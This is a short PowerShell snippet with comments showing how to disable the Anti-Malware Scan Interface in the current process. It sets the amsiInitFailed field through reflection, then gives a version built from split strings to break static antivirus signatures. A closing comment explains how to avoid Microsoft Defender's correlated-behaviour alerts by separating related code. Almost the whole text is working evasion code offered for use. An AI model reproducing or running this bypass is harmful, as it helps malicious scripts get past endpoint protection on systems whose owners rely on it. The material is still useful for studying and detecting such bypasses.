# Attempts to disable Anti-Malware Scan Interface (AMSI) within the current PowerShell process. This behavior is commonly blocked by antivirus software due to its association with malicious activity. 

[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)

# Object concatentation can be applied to break static signatures.

$Value="SetValue"

[Ref].Assembly.GetType('System.Management.Automation.'+'Amsi'+'Utils').GetField('amsi'+'Init'+'Failed','No'+'nPublic,S'+'tatic').$Value($null,$true)

# Note: Defender is not alerting on specific parameter values for .SetValue($null,$true), but rather on correlated PowerShell behavior. Separating related code can disrupt this correlation.
